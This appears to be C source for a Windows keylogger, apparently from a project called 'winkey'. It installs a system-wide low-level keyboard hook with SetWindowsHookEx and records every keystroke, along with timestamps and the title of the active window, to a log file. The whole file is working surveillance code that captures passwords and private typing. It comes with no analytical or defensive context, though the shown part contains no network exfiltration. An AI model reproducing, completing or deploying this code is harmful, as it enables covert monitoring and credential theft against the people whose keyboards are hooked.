#include "winkey.h"
#include <stdio.h>
#include <time.h>

static HHOOK hhkLowLevelKybd = {0};
static HWND currentForegroundWindow = NULL;

LRESULT CALLBACK KeyboardLLProc(int nCode, WPARAM wParam, LPARAM lParam) {
    KBDLLHOOKSTRUCT *p = (KBDLLHOOKSTRUCT *)lParam;

    HWND foregroundWindow = GetForegroundWindow();
    char title[256];

    if (foregroundWindow) {
        GetWindowTextA(foregroundWindow, title, sizeof(title));
    } else {
        snprintf(title, sizeof(title), "No Window");
    }

    if (foregroundWindow != currentForegroundWindow) {
        currentForegroundWindow = foregroundWindow;

        time_t now = time(NULL);
        struct tm timeinfo;
        localtime_s(&timeinfo, &now);

        char windowChangeMsg[1024];
        snprintf(windowChangeMsg, sizeof(windowChangeMsg),
                 "\n\n[%02d.%02d.%04d %02d:%02d:%02d] - '%s'\n",
                 timeinfo.tm_mday, timeinfo.tm_mon + 1, timeinfo.tm_year + 1900,
                 timeinfo.tm_hour, timeinfo.tm_min, timeinfo.tm_sec, title);
        log_file(windowChangeMsg);
    }

    if (nCode == HC_ACTION) {
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            const char *keyName = GetKeyName(p->vkCode);

            if (keyName != NULL) {
                log_file(keyName);
            } else {
                BYTE keyboardState[256];
                wchar_t buffer[5];
                GetKeyboardState(keyboardState);

                int result = ToUnicodeEx(p->vkCode, p->scanCode, keyboardState,
                                         buffer, 4, 0, GetKeyboardLayout(0));

                if (result > 0) {
                    buffer[result] = L'\0';
                    char utf8Buf[16];
                    WideCharToMultiByte(CP_UTF8, 0, buffer, -1, utf8Buf,
                                        sizeof(utf8Buf), NULL, NULL);
                    log_file(utf8Buf);
                }
            }
        }
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

void install_keyboard_hook(void) {
    if (create_log_file() != 0) {
        fprintf(stderr, "Failed to create log file\n");
        return;
    }
    hhkLowLevelKybd = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardLLProc, 0, 0);
}

void uninstall_keyboard_hook(void) { UnhookWindowsHookEx(hhkLowLevelKybd); }
